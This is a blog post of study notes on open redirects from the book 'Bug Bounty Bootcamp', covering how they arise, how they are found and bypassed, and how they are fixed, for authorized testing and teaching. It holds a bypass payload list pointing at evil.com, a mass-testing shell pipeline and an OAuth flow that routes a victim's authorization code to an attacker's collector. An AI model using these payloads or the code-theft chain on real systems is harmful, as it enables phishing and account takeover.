---
mermaid: true
title: "Bug Bounty Bootcamp: Part 7 - Open Redirects"
date: 2026-12-21 09:00:00 +0200
categories: [Cyber Security, Web Security]
tags: [bug-bounty, bug-bounty-bootcamp, open-redirect, phishing, oauth, web-security, vickie-li]
description: "The small bug that unlocks big ones. A study guide built from Chapter 7 of Vickie Li's Bug Bounty Bootcamp: what open redirects are, how parameter-based and referer-based redirects happen, how to find them, why they matter for phishing and for stealing OAuth tokens and secrets, how to bypass naive validation, and how to prevent them. Expanded with diagrams, extra sources and hands-on practice."
image:
  path: /assets/images/posts/bug-bounty-bootcamp/part-7-cover.png
  alt: "Bug Bounty Bootcamp Part 7 - Open Redirects"
series: "Bug Bounty Bootcamp"
toc: true
---

An **open redirect** lets an attacker use a trusted site to bounce victims to a site the attacker controls. On its own it's often rated low — but it's one of the most useful *building blocks* in bug bounty: it makes phishing links look legitimate, and it's the classic way to steal **OAuth authorization codes** and other secrets that ride along in redirects. This part explains how redirects become vulnerable, how to find and confirm them, how to bypass weak validation, and how to escalate their impact.

---

> **About this series.** I bought my own copy of *Bug Bounty Bootcamp* by Vickie Li (No Starch Press) and wrote these notes in my own words while studying it — a free, independent summary I'm sharing in the hope it helps someone getting into bug bounty. It is **not** a substitute for the book, which goes much deeper: if these notes help you, [buy a copy](https://nostarch.com/bug-bounty-bootcamp) and support the author. Everything here is for education and **authorized** testing only — test only systems you own or have explicit permission to test.
{: .prompt-info }

## Key Takeaways

- An **open redirect** happens when a site redirects users to a URL taken from **user-controlled input** without validating it against an allowlist.
- The two common sources are **parameter-based** (`?next=`, `?url=`, `?redirect=`) and **header/referer-based** redirects.
- Alone it's usually **low severity**, but it **chains**: convincing phishing, and theft of **OAuth codes/tokens** and other data leaked in the redirect or `Referer`.
- Find it by spotting redirect parameters, pointing them off-site, and watching for a `Location` header or client-side navigation to your domain.
- **Naive validation is bypassable** — allowlist checks that only match a substring, scheme tricks, `@` userinfo, and encoding all defeat weak filters.
- Prevent it by **not putting URLs in parameters**, using an **allowlist of relative paths or known hosts**, and validating the full parsed URL.

---

## What is an open redirect?

Web apps legitimately redirect users all the time — after login, back to a page you were viewing, off to a payment provider. To remember where to send you, they often store the destination in a parameter. When the app trusts that parameter and redirects to **whatever it contains**, an attacker can set it to their own site.

```mermaid
flowchart LR
    V["Victim clicks link to<br/>trusted.com/login?next=//evil.com"] --> T["trusted.com"]
    T --> R["Redirects to value of 'next'"]
    R --> E["evil.com<br/>(attacker-controlled)"]
```

The link *looks* like it goes to the trusted site — and it does, first — which is exactly why it's dangerous. The victim trusts the visible domain and follows the bounce.

---

## Where do open redirects come from?

```mermaid
flowchart TD
    subgraph P["Parameter-based"]
        P1["?next= / ?url= / ?return= / ?redirect="] --> P2["App reads param, sets Location"]
    end
    subgraph H["Referer / header-based"]
        H1["App redirects using Referer or Host"] --> H2["Attacker controls that header"]
    end
    subgraph C["Client-side"]
        C1["JS reads param"] --> C2["window.location = param"]
    end
```

- **Parameter-based** is the classic case: the destination lives in a query/body parameter (`next`, `url`, `return`, `returnUrl`, `redirect`, `dest`, `continue`, `goto`, `rurl`, `callback`). The server (or client JS) redirects to it.
- **Referer/header-based** redirects use a request header the attacker can influence, like `Referer` or `Host`, to decide where to send the user.
- **Client-side** redirects happen in JavaScript (`window.location = param`), overlapping with DOM-based issues.

---

## How do you find and confirm one?

1. **Hunt the parameters.** During recon (Part 5), note any request with a redirect-looking parameter, and check login, logout, SSO and "continue to" flows especially.
2. **Point it off-site.** Set the parameter to a domain you control (or a well-known one) and send the request.
3. **Watch the response.** A server-side open redirect returns a **3xx** with a `Location` header pointing at your domain. A client-side one navigates there via JavaScript.

```mermaid
flowchart LR
    F["Find redirect param"] --> I["Set it to //yourdomain.com"]
    I --> O{"Where do you land?"}
    O -->|"Location: yourdomain"| CONF["Open redirect confirmed"]
    O -->|"blocked / stays on site"| BYP["Try bypasses"]
    BYP --> O
```

> **Confirm the final destination, not just a 3xx.** Some apps redirect internally first or strip your value. Follow the full redirect chain and verify the browser actually ends up on your domain before you call it confirmed.
{: .prompt-info }

---

## Why do open redirects matter? (escalation)

The value is in what they chain to.

- **Phishing with a trusted domain.** `https://trusted.com/...?next=//evil.com` shows the real domain in the link; victims who check the domain are still fooled, and the bounce can land on a cloned login page.
- **Stealing OAuth codes/tokens.** OAuth and SSO flows redirect back to a `redirect_uri` carrying an **authorization code** or token. If you can influence that destination (an open redirect on an allowed host, or a loose `redirect_uri` match), the secret is delivered to you. This is the high-impact chain.
- **Leaking secrets via `Referer`.** When the redirect target is attacker-controlled, any token in the URL or page can leak to the attacker's server through the `Referer` header.
- **Bypassing SSRF/allowlist defenses.** An open redirect on an allowed internal host can turn a restricted fetch into a request to an attacker-chosen location (more in the SSRF part).

```mermaid
flowchart LR
    OR["Open redirect on trusted.com"] --> PH["Believable phishing link"]
    OR --> OAUTH["OAuth: code/token sent to attacker"]
    OR --> REF["Secrets leak via Referer"]
    OR --> SSRF["Redirect-based SSRF filter bypass"]
    OAUTH --> ATO["Account takeover"]
```

> **The redirect makes the chain.** By itself an open redirect may earn little. Attached to an OAuth `redirect_uri` that leaks an authorization code, it becomes account takeover. Always test whether a redirect you found sits on a flow that carries a secret.
{: .prompt-tip }

---

## How do you bypass weak redirect validation?

Developers often "validate" the destination with a quick string check that's easy to defeat. Common weak checks and bypasses:

| Weak check | Bypass |
| --- | --- |
| "Must contain `trusted.com`" | `https://evil.com/trusted.com`, `https://trusted.com.evil.com`, `evil.com?x=trusted.com` |
| "Must start with `/`" | `//evil.com` (protocol-relative → browser treats as host), `/\evil.com`, `/\/evil.com` |
| "Must start with `https://trusted.com`" | `https://trusted.com@evil.com` (userinfo — real host is `evil.com`) |
| Blocks `http://`/`https://` | `//evil.com`, `\/\/evil.com`, `https:evil.com` |
| Decodes once | Double/mixed encoding: `%2f%2fevil.com`, `%252f` |
| Strips `../` | Path tricks and backslashes browsers normalize differently |
| Allowlist by prefix | Open-redirect *on* an allowlisted domain, or subdomain you control |

The recurring theme: apps parse URLs differently from browsers. A value the server thinks is same-origin (`//evil.com`, `/\evil.com`, `https://trusted.com@evil.com`) can be interpreted by the browser as a jump to the attacker's host.

> **`@` and `//` are the workhorses.** `https://trusted.com@evil.com` sends the browser to `evil.com` while looking like `trusted.com`. `//evil.com` is a protocol-relative URL that keeps the victim's scheme but changes the host. Try both first against any filter.
{: .prompt-tip }

---

## How are open redirects prevented?

```mermaid
flowchart TD
    REQ["Redirect request with destination"] --> CHOICE{"Design"}
    CHOICE -->|"Best"| NONE["Don't accept full URLs<br/>map a token/ID to a known path"]
    CHOICE -->|"Good"| REL["Allow only relative paths<br/>reject //, \\, schemes, userinfo"]
    CHOICE -->|"If external needed"| ALLOW["Strict host allowlist<br/>validate parsed host exactly"]
    NONE --> SAFE["Safe redirect"]
    REL --> SAFE
    ALLOW --> SAFE
```

- **Avoid URL-valued parameters entirely** — store an identifier or a short token server-side and map it to a known destination.
- **Allow only relative paths** when you must echo a destination: reject anything with a scheme, `//`, `\`, or `@`, and validate with a real URL parser, not a substring check.
- **If external redirects are required**, match the **fully parsed host** against a strict allowlist (exact host, not "contains").
- For OAuth, **register exact `redirect_uri` values** and match them exactly — no wildcard subpaths, no "starts-with."

---

## Tools of the Trade

| Tool | Role |
| --- | --- |
| **gf** (`gf redirect`) | Pull redirect-param candidates from your URL corpus |
| **waybackurls / gau / katana** | Collect historical URLs full of `?next=`, `?url=` params |
| **Burp Repeater / Intruder** | Fuzz a redirect param with a bypass payload list |
| **OpenRedireX** | Async open-redirect fuzzer with a built-in bypass set |
| **nuclei** (`http/exposures`, redirect templates) | Quick templated detection at scale |
| **qsreplace** | Swap every param value with a payload across many URLs |
| **Collaborator / interactsh** | Confirm the browser actually reaches your host |

```mermaid
flowchart LR
    C["URL corpus (gau/katana)"] --> G["gf redirect -> candidates"]
    G --> Q["qsreplace '//collab' "]
    Q --> F["OpenRedireX / Burp Intruder (bypass list)"]
    F --> R{"Lands on your host?"}
    R -->|"Yes"| CHAIN["Check if param rides an OAuth/SSO flow"]
    R -->|"No"| MORE["Escalate bypass: @, \\, encoding, redirects"]
    MORE --> F
    CHAIN --> ATO["Code/token theft -> ATO"]
```

> **The highest value is on auth flows.** Run `gf redirect` but pay special attention to any redirect param that appears on `/login`, `/logout`, `/sso`, or an OAuth `redirect_uri` — that's where a redirect becomes account takeover rather than a low-severity note.
{: .prompt-tip }

---

## Command & Payload Cheat Sheet

```bash
# Harvest + test redirect params across a target at scale
cat urls.txt | gf redirect | qsreplace 'https://your.collab' | \
  httpx -silent -location -mc 301,302,303,307,308 | grep -i 'your.collab'

# Dedicated async fuzzer with a bypass payload set
python3 openredirex.py -l redirect-urls.txt -p payloads.txt --keyword FUZZ
```

Bypass payload set (drop into a param like `next=`, `url=`, `redirect=`):

```
//evil.com
https://evil.com
/\evil.com
/\/evil.com
https:evil.com
https://trusted.com@evil.com
https://trusted.com.evil.com
https://evil.com/trusted.com
https://evil.com?x=trusted.com
%2f%2fevil.com
%252f%252fevil.com
/%0d/evil.com
////evil.com
https://trusted.com%2f%2f..%2f%2fevil.com
javascript:alert(document.domain)        # client-side redirect sinks
```

OAuth-code-theft chain (the payout case): if `redirect_uri` allows an allowlisted host that itself has an open redirect, point the flow there so the `?code=` lands on your server:

```
https://provider/authorize?client_id=...&response_type=code
  &redirect_uri=https://allowed.target.com/cb?next=//your.collab
```

Then read the captured authorization code from your collector's logs and complete the token exchange (against your own test account).

---

## Good Practice and Common Pitfalls

- **Test every redirect parameter**, especially on auth and SSO flows — that's where the valuable chains live.
- **Try browser-vs-server parsing tricks** (`//`, `\`, `@`, encoding) before concluding a filter is solid.
- **Chain before you report.** An open redirect plus an OAuth code leak is a different (much higher) severity than the redirect alone — demonstrate the chain if it exists.
- **Don't over-claim a bare redirect.** Many programs rate standalone open redirects low or informational; lead with the chain, not the popup.
- **Check client-side redirects too** — `window.location = param` in JS is an open redirect even with no `Location` header.
- **Mind `Referer` leakage** — a redirect to your domain can hand you tokens the page or URL contained.

---

## Hands-On Practice

- Enumerate redirect parameters across a test app and confirm one with a `Location` header pointing to your domain.
- Defeat a naive "must contain the site's domain" check using `@` userinfo and a `trusted.com.evil.com` style host.
- Set up an OAuth lab (PortSwigger Academy) and show how a loose `redirect_uri` or open redirect leaks the **authorization code** to you.
- Build a redirect that leaks a URL token to your server via the **`Referer`** header and capture it in your access logs.
- Fix the vulnerable redirect by switching to a relative-path allowlist and verify your bypasses now fail.

---

## Frequently Asked Questions

**Why is an open redirect considered dangerous if it "just" sends users elsewhere?**  
Because it borrows the trust of a legitimate domain. A phishing link that genuinely starts at `trusted.com` defeats users who check the domain before clicking. More importantly, redirects carry data: OAuth flows pass authorization codes and tokens through the `redirect_uri`, and URLs can leak secrets via the `Referer` header. An open redirect positioned on one of those flows escalates from a cosmetic nuisance to account takeover.

**How do I tell a real open redirect from a normal redirect?**  
A normal redirect sends you to a destination the application chose. An open redirect sends you to a destination **you** supplied in input, with no meaningful validation. Confirm it by setting the redirect parameter to a domain you control and verifying the browser actually ends up there — follow the full redirect chain, because some apps bounce internally first or strip your value.

**My payload gets blocked — the app checks that the URL contains its domain. Now what?**  
Substring checks are weak. Try `https://trusted.com.evil.com` (your domain, with theirs as a subdomain label), `https://evil.com/?x=trusted.com` (theirs in the path/query), or `https://trusted.com@evil.com` (userinfo — the real host is `evil.com`). Also try protocol-relative `//evil.com` and backslash variants `/\evil.com`, which browsers resolve to your host even when the server thinks they're local.

**How do open redirects relate to OAuth account takeover?**  
OAuth redirects the user back to a `redirect_uri` carrying an authorization code. If the provider matches `redirect_uri` loosely (prefix or "starts-with"), or if an allowed host has an open redirect, you can make that code land on your server. With the code, you complete the token exchange and log in as the victim. That's why a "low" open redirect on an SSO host can be a critical finding.

**What's the correct fix?**  
Prefer not to accept full URLs at all — store a server-side token or ID and map it to a known destination. If you must echo a destination, allow only relative paths and reject schemes, `//`, `\` and `@`, validating with a real URL parser rather than string matching. When external redirects are genuinely needed, check the fully parsed host against a strict allowlist, and for OAuth register and match exact `redirect_uri` values.

---

## Related

- **[Part 6: Cross-Site Scripting](/posts/bug-bounty-bootcamp-part-6-cross-site-scripting-xss/)** — the injection class open redirects often chain with.
- **[Part 20: Single-Sign-On Security](/posts/bug-bounty-bootcamp-part-20-single-sign-on-security/)** — where loose `redirect_uri` handling turns a redirect into account takeover.
- **[Part 13: Server-Side Request Forgery](/posts/bug-bounty-bootcamp-part-13-server-side-request-forgery-ssrf/)** — redirects as a way to bypass SSRF allowlists.

---

## References

* [Bug Bounty Bootcamp — Vickie Li (No Starch Press)](https://nostarch.com/bug-bounty-bootcamp) — the book this series is built from.
* [HackTricks — Open Redirect](https://book.hacktricks.xyz/pentesting-web/open-redirect) — bypass payload reference.
* [PayloadsAllTheThings — Open Redirect](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Open%20Redirect)
* [PortSwigger research — Hidden OAuth attack vectors](https://portswigger.net/research/hidden-oauth-attack-vectors) — how redirects become OAuth takeover.
* [HackerOne Hacktivity](https://hackerone.com/hacktivity) — disclosed open-redirect and redirect-chain reports.
* [OWASP — Unvalidated Redirects and Forwards Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Unvalidated_Redirects_and_Forwards_Cheat_Sheet.html)
* [PortSwigger — DOM-based open redirection](https://portswigger.net/web-security/dom-based/open-redirection)
* [CWE-601: URL Redirection to Untrusted Site](https://cwe.mitre.org/data/definitions/601.html)
* [OAuth 2.0 Security Best Current Practice (redirect_uri)](https://datatracker.ietf.org/doc/html/draft-ietf-oauth-security-topics)

---

Open redirects abuse where a browser *goes*. The next bug abuses where a browser *is* — **Clickjacking**, where an attacker frames a real page and tricks a victim into clicking controls they can't see.
